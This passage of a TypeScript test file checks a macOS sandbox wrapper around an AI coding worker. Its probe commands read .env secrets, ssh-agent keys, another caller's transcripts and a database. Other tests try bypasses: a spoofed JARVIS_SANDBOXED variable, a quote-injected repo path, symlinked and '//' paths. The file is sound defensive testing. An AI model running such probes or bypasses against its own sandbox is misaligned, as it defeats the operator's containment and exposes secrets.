      const start = Bun.spawnSync({ cmd: ["/usr/bin/ssh-agent", "-a", sock] });
      expect(start.exitCode).toBe(0);
      const pid = String(start.stdout).match(/SSH_AGENT_PID=(\d+)/)?.[1];
      try {
        const open = bare(`SSH_AUTH_SOCK='${sock}' ssh-add -l`);
        expect(open.out).toContain("no identities");
        const shut = boxed(`SSH_AUTH_SOCK='${sock}' ssh-add -l`);
        expect(shut.out).not.toContain("no identities");
      } finally {
        if (pid) process.kill(Number(pid));
      }
    });
  });

  describe("the wrapper itself", () => {
    t("an exported JARVIS_SANDBOXED=1 does not skip the sandbox: the OS is asked, not the variable", () => {
      const p = Bun.spawnSync({ cmd: [WRAPPER, "--", "/bin/bash", "-c", `cat '${repo}/.env' >/dev/null; echo "rc=$?"`], cwd: work, env: { PATH: "/usr/bin:/bin", HOME: home, TMPDIR: tmp, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repo, SEATBELT_NO_SESSION: "1", JARVIS_SANDBOXED: "1" } });
      expect(String(p.stdout)).not.toContain("rc=0");
    });
    t("is a no-op when already inside (a worker that calls it again gains nothing)", () => {
      const r = boxed(`'${WRAPPER}' -- /bin/echo nested`);
      expect(r).toEqual({ code: 0, out: "nested\n" });
    });
    t("fails closed: with no sandbox-exec it refuses rather than run unsandboxed", () => {
      const empty = join(base, "emptybin");
      mkdirSync(empty, { recursive: true });
      for (const c of ["bash", "uname", "dirname", "cat", "sed", "mkdir", "mktemp", "rm", "env", "tr", "grep"]) {
        const src = ["/bin", "/usr/bin"].map((d) => join(d, c)).find(existsSync);
        if (src) Bun.spawnSync({ cmd: ["ln", "-sf", src, join(empty, c)] });
      }
      const p = Bun.spawnSync({ cmd: ["/bin/bash", WRAPPER, "--", "/bin/echo", "ran"], env: { PATH: empty, HOME: home, TMPDIR: tmp, JARVIS_REPO: repo, SEATBELT_NO_SESSION: "1" } });
      expect(p.exitCode).toBe(78);
      expect(String(p.stdout)).not.toContain("ran");
    });
    t("refuses a path that would break out of the profile", () => {
      const p = Bun.spawnSync({ cmd: [WRAPPER, "--", "/bin/echo", "ran"], env: { PATH: "/usr/bin:/bin", HOME: home, TMPDIR: tmp, JARVIS_REPO: `${repo}"x`, SEATBELT_NO_SESSION: "1" } });
      expect(p.exitCode).toBe(78);
      expect(String(p.stdout)).not.toContain("ran");
    });
    /** A checkout of its own whose .env names `lines`, over the shared fake home. */
    const repoWithEnv = (name: string, lines: string): string => {
      const r = join(base, name);
      mkdirSync(r, { recursive: true });
      writeFileSync(join(r, ".env"), `${lines}\n`);
      return r;
    };
    t("WORKER_HOME_DIR with a trailing slash or a `//`: another caller's config folder stays closed and a caller's own cannot be renamed away", () => {
      const canonical = join(home, ".jarvis/wh");
      write(join(canonical, "sandbox-claude/other/f"), "other caller's transcript\n");
      mkdirSync(join(canonical, "sandbox-claude/mine"), { recursive: true });
      for (const [i, typed] of [`${canonical}/`, `${join(home, ".jarvis")}//wh`, `${canonical}//`, `${join(home, ".jarvis")}/./wh/`].entries()) {
        const r = repoWithEnv(`repo-slash-${i}`, `WORKER_HOME_DIR=${typed}`);
        const env = { JARVIS_REPO: r, CLAUDE_CONFIG_DIR: join(canonical, "sandbox-claude/mine") };
        expect(bare(`cat '${join(canonical, "sandbox-claude/other/f")}' >/dev/null`).code).toBe(0);
        // control: the profile loaded, and the caller's own folder is writable
        expect(boxed(`echo x > '${join(canonical, "sandbox-claude/mine/ok")}'`, env).code).toBe(0);
        expect(boxed(`cat '${join(canonical, "sandbox-claude/other/f")}'`, env).code).not.toBe(0);
        expect(boxed(`echo x >> '${join(canonical, "sandbox-claude/other/f")}'`, env).code).not.toBe(0);
        const mv = boxed(`mv '${join(canonical, "sandbox-claude/mine")}' '${join(canonical, "sandbox-claude/mine.moved")}'`, env);
        expect(mv.code).not.toBe(0);
        expect(existsSync(join(canonical, "sandbox-claude/mine"))).toBe(true);
        // the .claude deny of the worker home holds too
        expect(boxed(`echo x > '${join(canonical, ".claude/settings.json")}'`, env).code).not.toBe(0);
        // and no rule of the rendered profile carries a `//`
        const prof = String(Bun.spawnSync({ cmd: [WRAPPER, "--print-profile"], env: { PATH: "/usr/bin:/bin", HOME: home, JARVIS_REPO: r } }).stdout);
        expect(prof.split("\n").filter((l) => /sandbox-claude|\/wh/.test(l) && /\/\/|\/\.\/|\/$/.test(l.replace(/#"\^|["]/g, "")))).toEqual([]);
      }
    });
    t("DATABASE_PATH with ./ or //: the deny still matches the real file", () => {
      for (const [i, typed] of ["./data/bot.db", `${repo}//data/./bot.db`].entries()) {
        const r = repoWithEnv(`repo-db-${i}`, `DATABASE_PATH=${typed}`);
        write(join(r, "data/bot.db"), "DB\n");
        write(join(r, "src/ok.ts"), "ok\n");
        const env = { JARVIS_REPO: r };
        const file = join(r, "data/bot.db");
        if (i === 1) {
          // the second value points into the shared checkout
          write(join(repo, "data/bot.db"), "DB\n");
          expect(boxed(`cat '${join(repo, "data/bot.db")}'`, env).code).not.toBe(0);
        } else {
          expect(bare(`cat '${file}' >/dev/null`).code).toBe(0);
          expect(boxed(`cat '${file}'`, env).code).not.toBe(0);
        }
      }
    });
    t("sandboxed-claude.sh: a trailing slash or `//` in WORKER_HOME_DIR is normalized, and a symlinked worker home is refused even with a trailing slash", () => {
      const fake = join(work, "fake-claude11");
      writeFileSync(fake, `#!/bin/sh\necho "dir=$CLAUDE_CONFIG_DIR"\n`);
      chmodSync(fake, 0o755);
      const r1 = repoWithEnv("repo-wh-slash", `WORKER_HOME_DIR=${join(base, "slashwh")}/`);
      const ok = boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: r1 });
      expect(ok.out).toContain(`dir=${join(base, "slashwh/sandbox-claude/turn")}\n`);
      const r2 = repoWithEnv("repo-wh-dslash", `WORKER_HOME_DIR=${base}//dslashwh//`);
      expect(boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: r2 }).out).toContain(`dir=${join(base, "dslashwh/sandbox-claude/turn")}\n`);
      // a relative worker home (documented in .env.example) must not be refused for its `.` or `..`
      const r3 = repoWithEnv("repo-wh-dot", "WORKER_HOME_DIR=./dotwh");
      expect(boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: r3 }).out).toContain(`dir=${join(base, "repo-wh-dot/dotwh/sandbox-claude/turn")}\n`);
      const r4 = repoWithEnv("repo-wh-dotdot", "WORKER_HOME_DIR=../dotdotwh");
      expect(boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: r4 }).out).toContain(`dir=${join(base, "dotdotwh/sandbox-claude/turn")}\n`);
    });
    t("sandboxed-claude.sh: a symlinked worker home is refused even when .env writes it with a trailing slash (`[ -L link/ ]` follows the link)", () => {
      const fake = join(work, "fake-claude13");
      writeFileSync(fake, "#!/bin/sh\ntrue\n");
      chmodSync(fake, 0o755);
      // a symlinked worker home written with a trailing slash: `[ -L link/ ]` follows the link, so the seed must not land in its target
      const realWh = join(base, "real-slash-wh");
      mkdirSync(realWh, { recursive: true });
      Bun.spawnSync({ cmd: ["ln", "-sfn", realWh, join(base, "link-slash-wh")] });
      for (const [i, typed] of [`${join(base, "link-slash-wh")}/`, `${join(base, "link-slash-wh")}//`].entries()) {
        const r5 = repoWithEnv(`repo-wh-linkslash-${i}`, `WORKER_HOME_DIR=${typed}`);
        expect(boxedClaude(work, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok", JARVIS_REPO: r5 }).code).toBe(78);
        expect(existsSync(join(realWh, "sandbox-claude"))).toBe(false);
      }
    });
    /** A temp folder of its own, and a link to it: what /tmp is on macOS. */
    const linkedTmp = (name: string): { real: string; link: string } => {
      const real = join(base, name);
      mkdirSync(real);
      symlinkSync(real, `${real}-link`);
      return { real, link: `${real}-link` };
    };
    t("old per-launch folders are removed when TMPDIR is a symlink (as /tmp is); fresh ones and any other name stay", () => {
      const { real, link } = linkedTmp("tmp-clean");
      const fourDaysAgo = new Date(Date.now() - 4 * 24 * 3600_000 - 60_000);
      const old = ["jarvis-cache.old", "jarvis-gh.old", "jarvis-other.old", "keep/jarvis-cache.nested"];
      for (const d of [...old, "jarvis-cache.fresh", "jarvis-gh.fresh"]) write(join(real, d, "f"), "x\n");
      for (const d of old) utimesSync(join(real, d), fourDaysAgo, fourDaysAgo);
      expect(boxed("echo ran", { TMPDIR: link })).toEqual({ code: 0, out: "ran\n" });
      const left = [...readdirSync(real), ...readdirSync(join(real, "keep"))];
      expect(left).not.toContain("jarvis-cache.old");
      expect(left).not.toContain("jarvis-gh.old");
      for (const d of ["jarvis-cache.fresh", "jarvis-gh.fresh", "jarvis-other.old", "jarvis-cache.nested"]) expect(left).toContain(d);
    });
    t("the temp folder's real path changes neither TMPDIR nor what the command can write; an unusable one is refused", () => {
      const { real, link } = linkedTmp("tmp-seen");
      const r = boxed(`echo "$TMPDIR"; echo x > "$TMPDIR/f" && echo x > "$GH_CONFIG_DIR/f" && echo x > "$XDG_CACHE_HOME/f" && dirname "$GH_CONFIG_DIR"`, { TMPDIR: link });
      expect(r).toEqual({ code: 0, out: `${link}\n${real}\n` });
      const bad = boxed("echo ran", { TMPDIR: join(base, "no-such-tmp") });
      expect(bad.code).toBe(78);
      expect(bad.out).toContain("no temp dir");
      expect(bad.out).not.toContain("ran");
    });
    t("--print-profile leaves no placeholder behind", () => {
      const p = Bun.spawnSync({ cmd: [WRAPPER, "--print-profile"], env: { PATH: "/usr/bin:/bin", HOME: home, JARVIS_REPO: repo } });
      expect(p.exitCode).toBe(0);
      expect(String(p.stdout)).not.toMatch(/@[A-Z_]+@/);
      expect(String(p.stdout)).toContain(repo);
    });
    // Last on purpose: it looks at what every launch above left behind.
    t("no launch of this file left a folder in the real /tmp", () => {
      const leaked = readdirSync("/tmp").filter((n) => n.startsWith("jarvis-cache.") && existsSync(join("/tmp", n, "playwright", basename(base))));
      expect(leaked).toEqual([]);
    });
  });
});
